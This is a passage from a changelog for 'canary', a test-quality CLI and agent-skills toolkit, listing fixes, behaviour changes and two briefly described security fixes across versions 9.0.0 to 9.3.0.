- **canary-cassandra reads `@covers` on every test in a file** (#1232). In a
  JS/TS file only the first test's annotation was read; every later one was
  dropped and the test fell back to import inference, so a wrong `@covers` claim
  went unchecked. The annotation is now read from the comment lines directly
  above the declaration (blank lines, block comments, and Python decorators
  included). An annotated target must also be referenced by code: the next
  test's `// @covers` comment no longer counts as a reference, which had cleared
  every test but the last when one annotation was repeated above consecutive
  tests.
- **A PR can no longer raise the perf ceiling (#1257).** Nothing compared
  `maxViolations` in `.harness/perf-baseline.json` with an earlier copy, so a
  raise with `measuredCount` moved to match passed every rule.
  `scripts/perf-ratchet.mjs` now takes `--base-baseline`, and on pull requests
  `harness-quality.yml` passes the merge base's copy. A higher ceiling exits 1.
  A base copy that is missing or unreadable exits 3. This mirrors the entropy
  fix (#1247).
- **A PR can no longer raise the entropy ceiling (#1247; #1258).** The test
  meant to stop a raised `maxFindings` in `.harness/entropy-baseline.json`
  compared the file with `HEAD:`, which is the same file, so it could never
  fail. A ceiling raised from 145 to 200 passed. `scripts/entropy-ratchet.mjs`
  now takes `--base-baseline`, and on pull requests `harness-quality.yml` passes
  the merge base's copy. A higher ceiling exits 1, and a base copy that is
  missing, not JSON or has no integer `maxFindings` exits 3.
- **The quality ratchets' scans run the CLI version they report** (#1248).
  `harness-quality.yml` resolved the floating `@harness-engineering/cli@12` once
  for `--cli-version`, but each of the six scans (docs, entropy and perf, at
  head and at merge base) resolved `@12` again in its own `npx` call. A 12.x
  published mid-run, or a runner cache serving a different 12.x, could hand a
  ratchet a report from an analyzer other than the one it certified, and head
  and base could disagree. The resolve step now exports
  `HARNESS_CLI_EXACT=<package>@<resolved>` and every scan uses it. The
  workflow-level pin still floats by design. It just stops floating inside a
  run. A malformed resolved version now fails the resolve step. A
  workflow-parsing test fails on any scan that floats or runs before the resolve
  step.
- **canary-cassandra sees typed helper declarations** (#1179). A same-file
  helper declared with a type annotation
  (`const parse: Parser = (...a) => parseArgv(a)`) was invisible to the
  local-declaration pattern, so a test that reached its target through it drew
  VAC-002. The pattern now accepts a one-line annotation, including a function
  type's own `=>`. Triage of the findings #1175 exposed on canary's own suites
  fixed five tests that were vacuous or absence-only with no precondition in the
  test; the remaining false-positive shapes are tracked in #1231, and a
  `@covers` bug found along the way in #1232.
- **`canary-katana`'s `unlinked` abstention now covers single-package repos with
  a root `test/` or `tests/`** (#1255). `src/services/widgetService.ts` and
  `test/widget-links.integration.test.ts` share no significant directory, so
  deleting every such integration test still exited 0. A deletion under the root
  `test/`/`tests/` now counts as related to an area with `risk_score` ≥ 0.7.
  When no remaining test imports that area, it is reported `unlinked`, at stake,
  and `--strict` exits 3. Lower-risk areas keep the #1246 rule: such a deletion
  leaves them alone. **Upgrade note:** strict consumers with this layout may see
  exit 3 for high-risk areas. Adding a test that imports the area clears it.
- **`canary-katana --strict` no longer exits 0 when it cannot tie a deleted test
  to a critical area** (#1253). Integration tests in a central `test/` directory
  often reach a service through a server module, over HTTP, with titles that
  describe behaviour. Deleting every one of them used to give no finding, no
  not-assessed entry and exit 0. Now, when a deleted test sits beside an area
  (near it, or sharing a significant directory such as the package) but cannot
  be tied to it, and no remaining test imports the area or is its own test file,
  the area is reported as not assessed with the new reason `unlinked`, at stake,
  and `--strict` exits 3. A deleted test that imports the area directly is now
  tied to it whatever its title says, so it alarms instead of being skipped. An
  area with a remaining test that imports it stays quiet. katana still does not
  follow imports transitively. **Upgrade note:** strict consumers with this
  layout may see exit 3 where they saw 0; adding a test that imports the area
  clears it.
- **`canary-katana`'s `diffscan.mjs` no longer contains a raw NUL byte**
  (#1250), so git, GitHub and grep show it as text again. Behaviour is
  unchanged. A new packaging test refuses raw control bytes in every `.mjs`
  under `agents/skills`.
- **`npm publish` no longer warns that both bins were "invalid and removed"**
  (#1252). The bins were never removed. npm rewrote the `./`-prefixed paths in
  `npm/package.json` and reported the rewrite in that wording. The paths are now
  declared in the form npm normalizes to, and so is `repository.url`, so a
  release prints no "auto-corrected" banner. Do not run `npm pkg fix` on this
  package. The release workflow now reads the published manifest back from the
  registry. It fails if any declared bin is missing and abstains with exit 3 if
  the version is not visible yet.
- **Behavior change: `canary review-test -f <value>` rejects a framework it
  cannot honour** (#1277). `--framework` accepted any value. Anything other than
  `pytest` silently ran the JS rules, so `review-test README.md -f bogus`, or a
  typo such as `-f Pytest` on a `.py` file, could print `✅ No issues found.`
  and exit 0: a false clean. The option is now limited to
  `pytest, playwright, vitest, k6`, and any other value is a usage error (exit
  2). Every documented value works as before.
- **`canary init <framework>` no longer calls a known framework unknown**
  (#1273). For a framework the registry knows but has no scaffold template for,
  init printed its guidance and then `❌ Error: exit 2` and the
  unknown-framework list. Only the guidance is printed now. The exit code (2) is
  unchanged.
- **`canary workflow discover` ignores a `jira_projects` value that is not a
  list** (#1281). `"jira_projects": "ABC"` in `.canary/company.json` used to
  start discovery for the projects `A`, `B` and `C`, and `{}` threw a raw
  `TypeError`. Only an array of strings is read now. Anything else reaches the
  existing "No project keys found." refusal (exit 1).
- **The MCP `canary__run_tests` tool reports the runner's real `passed` count**
  (#1282). It counted how often the word "passed" appeared in the output, so
  pytest's `3 passed` came back as `2`. It now reads the number from the
  runner's last `<n> passed` summary (pytest, Playwright, vitest) and keeps the
  old fallback when there is none. `failed` is still `0` or `1`.
- **`canary history` JUnit reading and flake reporting** (#1292, #1293, #1294,
  #1295).
  - Two tests with the same `classname::name` in different files are no longer
    folded into one `flaky` row. A failure in `a.test.js` followed by a pass in
    `b.test.js` used to read as a retry that passed, which hid the failure from
    the run's `failed` count. Retry folding is now keyed on file and name
    (#1294).
  - A numeric character reference above U+10FFFF (`&#x110000;`) in a JUnit
    report is kept as written instead of crashing `history record` with a
    `RangeError` stack trace (#1293).
  - `history flaky --min-rate abc` is a usage error. It used to read `NaN`,
    match nothing and print a clean "No tests above NaN% flake rate" with
    exit 0. Every value accepted before (`10`, `2.5`, `10%`) still works
    (#1295).
  - The `runs_read` / `flaky_measurable` disclosure now describes the same
    newest-by-timestamp window the flake query reads. In a backfilled store it
    could describe a different run and claim `flaky_measurable: "yes"` over a
    window that could not measure retry flakes (#1292).
- **Guardian adjudication no longer over-counts true positives** (#1276, #1278,
  #1279). Derived adjudication (ADR 0025) read a finding's absence from the last
  sticky revision as proof it was fixed. That evidence is now refused when it
  cannot show it, and the finding is classified `ambiguous` (excluded from
  precision) instead: when the last sticky was cut for size or ran without
  usable coverage (#1276), and when GitHub returned no `patch` for the file, so
  a reviewer's `canary:allow-untested` suppression was invisible (#1278). A
  suppression on an added line that starts with `++` (such as `++count;`) is now
  read instead of being skipped as a diff header (#1279). Counts can only move
  from true positive to ambiguous, so the precision behind soft-to-hard
  promotion is no longer inflated.
- **Guardian `pr-check` reads the paths a diff really names** (#1280, #1300).
  Without `--diff`, the local `git diff` that `pr-check`, `author-plan` and the
  pre-commit flow run now passes fixed flags, so a user's `diff.mnemonicPrefix`,
  `color.ui=always` or `diff.external` setting can no longer produce `w/…`
  paths, which broke suppressions and could fail `--gate hard`, or zero parsed
  units (#1300). A plain `diff -u` header with a tab-separated timestamp no
  longer leaks the timestamp into the file path, which had dropped every file
  from the check (#1280).
- **Guardian's heuristic coverage tier no longer reads untested code as covered,
  or misses real tests** (#1286, #1287). It skips `node_modules` and `.git`, so
  a dependency's own `*.test.*` file that mentions a common stem such as `index`
  or `utils` no longer marks a repo file covered (#1287). Under the default repo
  root it no longer cuts the first character off every test path, which had
  hidden `tests/` files not named `test_*.py` and printed evidence such as
  `referenced by ests/...` (#1286).
- **Guardian type-only detection is not fooled by `/*` inside a string**
  (#1285). A types file holding a literal such as `'**/*.test.ts'` read as one
  unclosed block comment, so runtime code after it was suppressed as type-only
  and never judged. Quoted text is now skipped before looking for a comment.
- **Guardian's coverage delta no longer reports a `covered_lines`-only
  coverage-json as compared and clean** (#1288). Such a report records only
  covered lines, so both sides scored 100% and a real drop went unseen. Those
  units are now unscoreable and listed in the existing "head-only" notice.
  Reports that can express a miss are unchanged.
- **Guardian's sticky PR comment** (#1272, #1274). A 403 on the comment
  **lookup** now degrades the same way a 403 on the write does. Before, a token
  that could not list comments, as on many fork PRs, crashed `pr-check` with a
  `GitHubPermissionError` (#1272). The diff-provenance line is now counted in
  the comment's 60,000-character budget, so a comment that fills the budget no
  longer overshoots it (#1274).
- **Guardian commands abstain on malformed input instead of crashing** (#1289,
  #1299, #1303). `guardian analyze --spec-before/--spec-after` skips an empty
  OpenAPI path item (`/x:` with no body) instead of throwing a `TypeError`
  (#1289). `guardian analyze --coverage` skips an `endpoints` row with no string
  `path` or `method` (#1299). `guardian mutation --report` exits 3 with a reason
  when a Stryker file entry has no `mutants` list or a mutant has no `location`.
  Before, it crashed with exit 1, which ADR 0009 defines as "survivors", so a
  crash read as a verdict (#1303).
- **Guardian's weak-test check sees past a regex literal with a bracket**
  (#1304). A regex such as `/\(/` in an assertion-free test left the bracket
  count open, so the test ran on into the next one and borrowed its `expect`.
  Regex literals are now blanked like strings and comments, and `a / b / c` is
  still read as division.
- **LINT-006 counts unittest `self.assert*` calls as assertions** (#1309). Every
  `unittest.TestCase` test using `self.assertEqual` and friends was reported as
  containing no assertions.
- **`canary heal-test --pattern` no longer adds `await` to sync Python tests**
  (#1308). HEAL-003 rewrote `page.click(...)` as `await page.click(...)` inside
  a plain `def`, which is a `SyntaxError`. HEAL-003 no longer runs on `.py`
  files. HEAL-001 still does. An async Python test missing an `await` is no
  longer auto-fixed.
- **Generated tests see imports that span several lines** (#1301). The pattern
  matcher missed any `import { … } from '…'` wrapped over several lines, which
  is how a formatter writes a long one. Those imports now count toward the
  project's `common_imports` and `assertion_style`.
- **`canary vacuity-check` no longer hangs on a file that opens with a blank
  line** (#1307). When a test file started with an empty line followed only by
  blank, comment or decorator lines before its first test, the `@covers`
  look-back looped forever, which also stalled the promotion gate. This was a
  regression in the unreleased #1232 fix above, so 9.2.0 is not affected.
- **Internal** (#1243, #1245; #1261; #1275).
  - `branch-prune`, `rewind-replay` and `order-cli` tests build each git fixture
    once and copy it per test, so their hooks no longer time out under load
    (#1243, #1245; #1261).
  - The leak gate's file scan now matches denylist terms that end in
    punctuation, such as `+` or `.`. Before, `\b` boundaries made those terms
    match nothing, so the gate failed open for them (#1275).

### Security

- **MCP server: every file tool is contained to the user's project** (#1327,
  [GHSA-5c33-fcc5-v844](https://github.com/bop-clocktower/canary/security/advisories/GHSA-5c33-fcc5-v844)).
  The served root is now the user's project, `CLAUDE_PROJECT_DIR` and then the
  working directory, never the plugin install directory, and every path argument
  is resolved and contained against it. Before, `init_suite`, `analyze_file`,
  `migrate` and `run_tests` had no containment, and `write_test_file` checked
  one path and wrote another. Users running canary as a Claude Code plugin were
  affected. Upgrade to 9.3.0.
- **Guardian's report readers treat report paths as data** (#1328,
  [GHSA-w522-r2v2-gcc3](https://github.com/bop-clocktower/canary/security/advisories/GHSA-w522-r2v2-gcc3)).
  The lcov, Cobertura, coverage-json, JUnit and Stryker readers keyed per-file
  data on the report's own path strings, so a `__proto__` path in an untrusted
  report, such as one from a fork PR's CI run, could write to
  `Object.prototype`. Every such map is now a `Map` or a null-prototype object
  read through `Object.hasOwn`. Upgrade to 9.3.0.

## [9.2.0] - 2026-10-09

### Added

- **`critical-areas.json` areas may declare `symbols`** (#1242), for example
  `["pricingEngine", "quoteTotal"]`. `canary-katana` matches them in place of
  the path basename. The field is optional. The file now has a contract,
  `lib/contracts/critical-areas.v1.schema.json`, checked by
  `lib/contracts/critical-areas.mjs`. A bad entry is reported, not guessed at.
  `risk_score` may still be a number, a numeric string or `null`, as katana
  always read it.
- **Docs coverage has a floor that only moves up** (#1241).
  `scripts/docs-ratchet.mjs` now also fails when coverage falls below
  `minCoveragePercent` in `.harness/docs-coverage-baseline.json` (16.86%,
  measured at 17.86% = 70/392 on CLI 12.10.1). Before this, PRs that only added
  undocumented files passed the #865 identity rule while coverage fell. The
  floor has one point of headroom (23 undocumented files at 392 scanned), a
  shared budget: once it is spent, the next PR adding an undocumented file
  fails. It is raised by a reviewed restamp, and a pull request that lowers it
  fails against the merge base's copy. A report with zero files, zero documented
  files, or one that cannot be read abstains with exit 3, and so does a report
  from a CLI other than the one that measured the floor. A rehearsal fixture
  proves both docs rules still fire (ADR 0018).

### Changed

- **`canary-katana --strict` exits 3 when the diff touched an area it cannot
  assess** (#1242). Before, it exited 0. "Touched" means a deleted test was
  named for the area or imported it. A real alarm still exits 1 and outranks
  this. A not-assessed area the diff does not touch is listed but leaves the
  exit code alone. It also exits 3 when deletions were captured but the
  critical-areas file lists 0 areas. A file with no `areas` list at all now
  degrades to recording-only instead of reading as zero areas.
- **`critical-areas.json` entries are now validated** (#1242). An entry with no
  `path`, a negative or non-numeric `risk_score`, or `symbols` that are empty or
  under 3 letters or digits is reported as `invalid-area` instead of being read
  on a guess.
- **Derived symbols skip role words** (#1242). `invoice.service.ts` now matches
  on `invoice.service` and `invoice`, no longer on `service`, which matched
  every `XService` test.

### Fixed

- **Two weekly scheduled workflows stopped running, and nothing turned red**
  (#1235). `harness-architecture.yml` and `arch-snapshot.yml` had not fired a
  scheduled run since 2026-09-07, while a sibling at :23 past the hour kept
  firing. Both are moved off the top of the hour. A new `schedule-watchdog.yml`
  (on push to `main`, plus a daily backup run) fails when a watched weekly
  schedule has not run within 8 days, abstains (exit 3) when it cannot read the
  run history, and writes its report to the job summary even on a red run.
- **An unbuilt engine failed the `agents/skills` suite once, by name** (#1221,
  #1229). The suite depends on the built `ts/dist` engine. In an unbuilt
  worktree it used to report 16 unrelated-looking assertion failures. A vitest
  global setup now resolves the engine the same way the CLI does and fails the
  run once with a message naming the missing build. It warns, without failing,
  when `ts/src` is newer than `ts/dist`.
- **canary-katana's last-coverage alarm can fire for an area with a generic
  name** (#1242). A test anywhere in the repo whose name contained the area's
  basename counted as remaining coverage. So `engine.ts`, `rules.ts` or
  `auth.ts` always read as covered, and their alarm could never fire. In one
  consuming repo, deleting all 234 tests of its highest-risk area produced 0
  findings and exit 0 under `--strict`. Both ends of the check are now tied to
  the area. The deleted test must have been near it, named for it, or importing
  it, so an unrelated test that merely shares the word is not a coverage loss. A
  remaining test counts only near the area (the same significant directories as
  a path suffix, or a test directory inside or beside it) or when it imports the
  area's module. Python `import … as`, `from … import *`, package subpaths,
  scoped aliases and barrel indexes are read. Areas katana still cannot alarm on
  are reported as **not assessed**, with a reason (`symbol-saturated`,
  `no-symbol`, `invalid-area`), in the text output and in `--json` `areas`. So
  "0 alarms" no longer reads as a clean pass when katana could not check.
- **Vendored `agents/skills/lib` no longer fails a consumer's lint** (#1234).
  `is-main.mjs` (new in 9.1.0) and `contracts/validate.mjs` read the bare
  `process` global, `contracts/validate.mjs` the bare `console`, and
  `contracts/document.mjs` and `contracts/field-checks.mjs` the bare `URL`: each
  is `no-undef` under a flat config that declares no Node globals for that path,
  so a repo vendoring the lib (for example at `.canary/lib/`) could not commit
  it without editing upstream code. `process` and `URL` are now imported from
  their `node:` modules, and `console` is read as `globalThis.console`
  (`globalThis` is an ES builtin). Every Node module in `agents/skills/lib`
  lints clean with no globals declared: a test runs ESLint's `no-undef` over
  each one with ES builtins only. `lib/site-kit/` is browser code (`document`,
  `customElements`, `HTMLElement`) and is linted against browser globals only,
  so a consumer linting a vendored copy needs a browser-globals config for that
  path. `contracts/validate.mjs` also moves to the shared `isMain` guard: it was
  the one entry point #1182 missed, so run through a symlink it validated
  nothing and exited 0.
- **canary-starling no longer writes a feed `canary contract validate` refuses**
  (#1225). Starling judged timestamps with `Date.parse`, which rolls
  `2026-02-30` over to `03-02`, so a history row, a ci-ready report or a katana
  ledger row dated that way reached the feed and the validator's `real-dates`
  rule refused the whole document. Starling now uses the validator's own
  timestamp and `repo-relative` checks (`lib/contracts/field-checks.mjs`) and
  leaves such a row out, naming it. The validator's timestamp pattern is now
  read from `run.v1.schema.json` instead of copied.
- **Contract rule `repo-relative` refuses `.` and drive-relative `C:x`**
  (#1225). A `file` that names the repository root (`.`, `./`, `a/..`) or a
  drive-relative path passed as repo-relative; the run contract already said
  `file` is "never a drive letter" and a path `git ls-files` could print.

## [9.1.0] - 2026-10-07

**Upgrading from npm 8.0.0? Read the 9.0.0 breaking changes first.** v9.0.0 was
tagged and has a GitHub Release, but its npm publish failed (#1185), so on npm
this release follows 8.0.0 directly. Everything in 9.0.0 ships here, including
its [breaking changes](#900---2026-10-05) to exit codes, stream routing and two
`--json` shapes.

### Added

- **The ingest reporter exports `toRunRecord` and `runFilePath`** from
  `canary-test-cli/reporter`, beside `buildPayload`: build a `canary.run/1`
  record from an ingest payload (for example after `merge-reports`) and name its
  shard-aware file (#1151).
- **`canary ci-ready --json` carries its numbers.** Each check gains
  `measure: {value, unit, denominator}` (`null` when the check measured nothing
  — a skip, a window under 10 runs, or a flake zero the reader could not
  observe) and the report gains `observed_at`. Text output is unchanged (#1151).
- **The ingest reporter can write a `canary.run/1` file.** Set `runFile`
  (`CANARY_RUN_FILE`) with `scopeId`/`scopeEnv`; sharded runs write one file per
  shard. Off by default; the ingest payload is unchanged (#1151).

### Changed

- **The TestTracker reporter is now the ingest reporter.** The import path
  `canary-test-cli/reporter` is unchanged. Env vars are now `CANARY_INGEST_*`
  (`CANARY_INGEST_URL`, `CANARY_INGEST_TOKEN`, `CANARY_INGEST_SUITE`, …). The
  old `TESTTRACKER_*` names still work for one release and print a deprecation
  notice; when both are set the new name wins. Docs moved to
  `docs/wiki/Ingest-Reporter.md`.
- **Ingest reporter: `collected`, `area`, retry and preflight** (#1150). The
  reporter now sends `collected`, every test Playwright collected, which is the
  denominator that separates "not covered" from "did not run" (`[]` for an empty
  suite). It is left out, with a log line saying why, when the run is a shard,
  uses `--grep`/`--grep-invert` or skipped a configured project, because a
  partial list would shrink the suite's denominator;
  `CANARY_INGEST_COLLECTED=false` opts out a job running
  `--last-failed`/`--only-changed`. It sends a per-test `area` from an `area`
  annotation or an `areaMap` glob (`CANARY_INGEST_AREA_MAP`), and never a folder
  name. It retries 5xx, 429, timeouts and network errors (3 attempts, 30 s each,
  `Retry-After` up to 65 s) but not 4xx, caps error text (ANSI stripped, 4 KB /
  8 KB) and drops the catalog before it would exceed the body limit. Before the
  run it calls `GET /api/ingest/whoami` and logs the tenant; a rejected token is
  a warning, and the push still decides. A run that is not ingested, or a
  `collected_count` mismatch, ends in a warning plus a GitHub Actions
  annotation; `--list` pushes nothing.
- **Ingest reporter: titles and tags** (#1183). `titleFormat: 'clean'`
  (`CANARY_INGEST_TITLE_FORMAT`) drops the project from the title
  (`file > describe > title`), so a multi-browser suite reports each test once;
  the identity still comes only from the test itself, so it never collides or
  changes between shards. It is opt-in because `full_title` is the dashboard's
  identity key; `legacy` stays the default. Every row is tagged
  `project:<name>`, dependency and teardown projects are tagged `dependency` /
  `teardown`, and `test.fixme` is tagged `fixme`, with any fixme/skip reason
  forwarded as `reason:<text>`.
- **Ingest reporter: no silent no-ops.** An empty `CANARY_INGEST_*` var no
  longer hides its legacy alias, an invalid optional setting falls back to its
  default with a warning instead of turning pushing off, and a CI run with no
  url or token says which one is missing.

### Fixed

- **Releases publish to npm before announcing, and no longer depend on a stored
  token** (#1185). v9.0.0 created its GitHub Release, then failed to publish
  because the stored npm token had expired, leaving a release nobody could
  install. The release workflow now publishes first and uses npm trusted
  publishing (OIDC, npm ≥ 11.5.1), so there is no secret to expire. A re-run
  skips a version npm already has instead of failing.
- **`canary-blackhawk` and `canary-savant` no longer read a quote in a comment
  or regex literal as a string delimiter** (#1192). In a JS/TS test file,
  `run(/* it's */ label('Date.now()'))` or
  `expect(x).toMatch(/it's/); label('Date.now()')` opened a phantom string that
  closed at the fixture's quote, so the fixture read as code and fabricated a
  `BH001` (or `SV003`), and a real call after the phantom was suppressed. The
  per-line helper now reads each line through a twin with those quotes replaced
  (`/` is a regex only where an expression may start, so `a / b / c` is still
  division). Python and PHP files read exactly as before.
- **A `test.fail()` test that unexpectedly passed is `failed`, not `flaky`**
  (#1194). `canary history` Playwright ingest and `canary-test-reporter` counted
  any failing test with a passing attempt as a recovered flake, so an unexpected
  pass (`expectedStatus: "failed"`, attempt `passed`) read as `flaky` while
  Playwright and the ingest reporter fail the run. An attempt now counts as a
  recovery only when it matched the test's `expectedStatus` (default `passed`).
- **canary-starling marks an unread katana ledger.** A dark ledger was only
  named on stderr, so `register: []` read the same as an empty ledger. The feed
  now carries a `not-assessed` assessment (`canary.katana` / `register`) with
  the reason, and the site kit's register panel and summary tile show "not
  assessed" instead of "no entries"; an empty register without the marker counts
  as 0 (#1199).
- **`canary migrate` detects a JS suite from any package script or its
  dependencies** (#1205). The script probe read only `scripts.test`, so a
  multi-target package exposing only `test:<variant>` scripts (`wdio run …`)
  detected as `unknown`, and nothing read `package.json` dependencies even
  though the follow-up claimed "no … dependency … matched". Every other script
  is now scanned after `scripts.test` (so existing results are unchanged),
  skipping npm lifecycle hooks (`postinstall: playwright install` is not test
  evidence) and the `pre`/`post` hooks of declared scripts; the evidence names
  the script (`package.json (scripts.test:wdio:android)`). A new dependency
  tier, below scripts and above the language fallback, maps
  `@wdio/cli`/`webdriverio`, `@playwright/test`, `vitest` and `k6` to their
  registered framework. At a workspace root whose packages carry findings, both
  new tiers are withheld — root scripts usually delegate to one package and root
  dependencies are hoisted tooling — so neither masks the package suites. The
  unresolved-framework reason now names only the probes that ran; config files
  are still looked for at the probed root only (#1212).
- **`canary migrate --apply` exited 0 after deploying zero overlay skills**
  (#1207). On a tree where `migrate --check` abstains (exit 3) because no
  overlay skill's `deploy_to` covers the resolved shapes, `--apply` reported
  success. It now uses `--check`'s denominator: an `--apply` from an overlay
  that matches zero skills prints the same `Abstained ... not a pass` block and
  exits 3, and `--json` gains an additive `abstained` key. A re-apply where
  every skill is already current still exits 0, as do the dry run and an
  `--apply` with no overlay (scaffold only).
- **`canary overlay lint` called `mobile` a typo** (#1206). Its `deploy_to`
  allow-list was a hand-kept copy of five shapes, so `mobile`, `accessibility`,
  `visual`, `contract`, `mutation`, `integration`, `synthetic_data` and the
  other shapes canary's own classifier and probes emit drew a "probably a typo"
  warning. The shapes now live in one list, `ts/src/core/test-shapes.ts`: the
  classifier and probes are typed against it, and the lint reads a verbatim
  mirror that `npm/scripts/sync-gate-result.mjs --check` (npm's `pretest`) keeps
  from drifting. Custom shapes still warn, never error.
- **Skill CLIs ran nothing through a symlink or a URL-encoded path** (#1182).
  All 14 skill `cli.mjs` entry points compared `import.meta.url` with a
  hand-built `file://${process.argv[1]}`, which is false through a symlink
  (macOS `/tmp`, symlinked checkouts or runner temp dirs) and for paths needing
  URL-encoding; the CLI then printed nothing and exited 0. They now share
  `agents/skills/lib/is-main.mjs`, which compares resolved real paths, and the
  CLI conformance suite spawns every CLI both ways.
- **Repo scripts ran nothing through a symlink** (#1189). Seven `scripts/*.mjs`
  entry guards compared `import.meta.url` with `pathToFileURL(process.argv[1])`,
  and `npm/scripts/sync-gate-result.mjs` (npm's `pretest` drift gate) compared
  `process.argv[1]` with `fileURLToPath(import.meta.url)`. Both are false when
  the script is reached through a symlink, so the script printed nothing and
  exited 0: a drifted mirror passed `--check`, and `rehearse.mjs` reported
  nothing. They now compare resolved real paths (`scripts/lib/is-main.mjs`,
  inlined in the npm script), and a test spawns every guarded script through a
  symlink in a path containing a space.
- **`sync-gate-result --check` passed silently when an engine source was
  missing** (#1196). Inside a canary checkout (marked by `ts/package.json` or
  `.git` beside `npm/`), an unreadable `ts/src/core/<file>` now exits 3
  (abstained) and names the path, instead of exiting 0 having compared nothing.
  A real drift still exits 1 and outranks the abstention. Outside a checkout it
  still exits 0, but prints a one-line note that the check was skipped.
- **`.tsx`/`.jsx` component tests are scanned** (#1180). They were outside
  `JS_TEST_EXTENSIONS`, so `canary-cassandra`, `review-test` and the test
  inventory skipped them without saying so (on one real monorepo, ~87 of ~380
  test files). Reading them safely needed JSX awareness: an apostrophe in JSX
  text (`<p>It's</p>`) opened a phantom string that swallowed the next line's
  `expect(...)`. Quote characters in JSX children text are now masked before the
  string blankers run (`core/jsx-text.ts`), only for `.tsx`/`.jsx`; `.ts` and
  `.js` are unchanged.
- **`canary-blackhawk` and `canary-savant`: an apostrophe in JSX text no longer
  hides or invents findings** (#1188). Both skills scan `.tsx`/`.jsx`, but their
  per-line string helper read `<p>It's</p>` as an open quote for the rest of the
  line. A real finding after it was dropped (`render(<p>It's {Date.now()}</p>)`
  lost `BH001`), and a quoted fixture after it was read as code
  (`render(<p>It's</p>, label('Date.now()'))` gained a false `BH001`). The
  skills now mask JSX children text the way the engine does, through a
  self-contained port in `agents/skills/lib/jsx-text.mjs`, and read each line
  against the masked source. Savant's teardown pairing (`SV002`) and restore
  detection (`SV003`) read the masked source too. Only `.tsx`/`.jsx` change;
  every other file reads exactly as before. In JSX children, a
  `// blackhawk-ignore` or `// savant-ignore` line is rendered text, so it no
  longer applies; use `{/* blackhawk-ignore ... */}` there.
- **JSX masking: a closing tag closes only its own element** (#1193). A
  type-level generic misread as an element (`render: <T>(x: T) => string`) was
  "closed" by any later `</b>`, even one inside a string, and every line between
  was blanked, so assertions and findings there were lost. That applied to the
  engine (`core/jsx-text.ts`) and the skills' copy alike. Recovery now also
  marks every unclosed `<` of a failed pass at once, so a file with more than 64
  such generics is still masked instead of read raw. That recovery spares a real
  element whose own closing tag was seen, so a generic in its attribute
  (`value={{ fmt: (cb: <T>(x: T) => void) => cb }}`) no longer unmasks its
  children. Tag names compare with whitespace and comments dropped, so
  `<Foo .Bar>…</Foo.Bar>` balances. A conformance suite holds the two maskers to
  the same output.

- **Ingest reporter: sharded pushes no longer discard each other** (#1148).
  Every shard of one workflow run sent the same `canary_run_id`, so the first
  shard won and every later shard was silently dropped as a duplicate. The id
  now carries the shard (`42-1-s2of4`), and a duplicate response that stored a
  different number of rows is a warning, not a success line.
- **Ingest reporter: `timedOut` and `interrupted` keep their meaning** (#1149).
  `timedOut` is sent as `timed_out`. `interrupted` was sent as `skipped`, which
  dropped it from the pass-rate denominator; it is now `failed`, tagged
  `interrupted`, with an `interrupted:` error.
- **Ingest reporter: tags and run timing** (#1176). A tag in both a describe and
  a test title is sent once, and a `merge-reports` push carries the original
  run's start and duration instead of the merge step's ~0 s. Fractional and
  negative (`-1`, never started) durations, which the ingest schema rejects
  along with the whole run, are rounded or omitted.
- **Ingest reporter: `test.fail()` tests report what Playwright reports**
  (#1186). Status was mapped from the last attempt, so an expected failure was
  sent as `failed` and turned a green run red, and a `test.fail()` test that
  unexpectedly passed was sent as `passed` inside a failed run. Status now comes
  from `test.outcome()` first: `expected` is `passed`, `unexpected` is `failed`
  (or `timed_out`). An interrupted test is still sent as `failed`. An unexpected
  pass now carries Playwright's `Expected to fail, but passed.` and an
  `expected-failure` tag, and an expected failure's error is no longer sent, so
  it cannot become the reason of a `flaky` or merged row. **Suites already using
  `test.fail()` will see a step in dashboard history at upgrade:** expected
  failures move from `failed` to `passed`, unexpected passes from `passed` to
  `failed`.

## [9.0.0] - 2026-10-05

### Breaking changes: upgrading from 8.x

Exit codes, stream routing and two `--json` shapes changed. Each item below says
what a script or consumer has to do; the full entries are under **Changed**.

- **`canary run` exits 1 when the test it ran failed, and
  `canary init <unknown-framework>` exits 2** (#1007, PR #1036). Both exited 0.
  A pipeline that relied on exit 0 from a red run must now handle the non-zero
  code explicitly.
- **More failures exit non-zero, and errors move to stderr** (#1040, PR #1063).
  `canary init` on a known framework with no template exits 2 (was 0).
  `migrate`, `heal-test` and `ticket-update` print their failure reports on
  stderr, not stdout. `canary run` passes the runner's stderr through to stderr;
  its `Result: Failure (Exit N)` line stays on stdout. Scripts that parsed these
  errors from stdout must read stderr.
- **`canary migrate --check` with no overlay exits 3, not 0** (#1065, PR #1069).
  Nothing was checked, so the run abstains. The notice moves to stderr, and
  under `--json` stdout is empty on this path. Track an overlay
  (`canary overlay add`) or pass `--from <overlay>`, or treat 3 as "not
  checked".
- **`canary history flaky --json` and `canary analyze flaky --json` emit an
  object, not an array** (#604, PR #987). Read the rows from `.rows`; the object
  also carries `window_requested`, `runs_read`, `sufficient`, `flaky_measurable`
  and `disclosures`. The all-clear line now needs at least 10 runs, and
  `canary ci-ready`'s flakiness check warns, rather than passes, below 10.
- **The flaky surfaces rank and judge on cross-run flips too** (#604, PR #989).
  The `--json` envelope gains `flips_measured`; rows gain `flip_count`,
  `flip_rate_pct`, `observed` and `alternating`, and a row appears when either
  the flake rate or the flip rate crosses the threshold. The human table gains
  `Flip %` and `Flips/Observed` columns. `ci-ready`'s 10% flakiness threshold
  applies to `max(flake, flip)`, so a suite that passed in 8.x can now fail it.
- **Run-history rows are schema v3** (#461, PR #1025). 9.0 reads v2 and v3 rows,
  but canary 8.x refuses v3 rows. Upgrade every job that reads or writes a
  shared history store (for example a cached `history-v2.jsonl`) together.

Stricter behaviour that may also turn a previously green script red:

- Code-bearing skills run in the caller's directory, and canary-savant,
  canary-blackhawk and canary-cassandra exit 2 (was 1) on a path that does not
  exist (#955, PR #958).
- `canary migrate --dry-run` and `--apply` abort when two workflow templates
  would install to the same filename (#1008, PR #1096).
- A `canary:allow-untested` pragma with no reason no longer suppresses the
  guardian finding (PR #993).
- `history flaky --window`, `history summary --runs`,
  `guardian precision --days` and `guardian watch --interval` reject zero,
  negative and non-numeric values with exit 2 (PRs #1002, #998).

### Added

- **canary-question: evidence brief for one failing test** (#613).
  `canary skills run canary-question -- --test NAME` reads the run-history
  store, and optionally a git diff of the culprit range (`--repo`) and one
  Tier-0 detector `--json` envelope (`--findings`). It lists the evidence for
  and against three hypotheses in a fixed order: defect in the test, defect in
  the system under test, environment, and what observation would help tell them
  apart. It is built not to pick one: a test asserts that a list of verdict
  phrases and keys is absent from the output of the 14 fixtures. A signal that
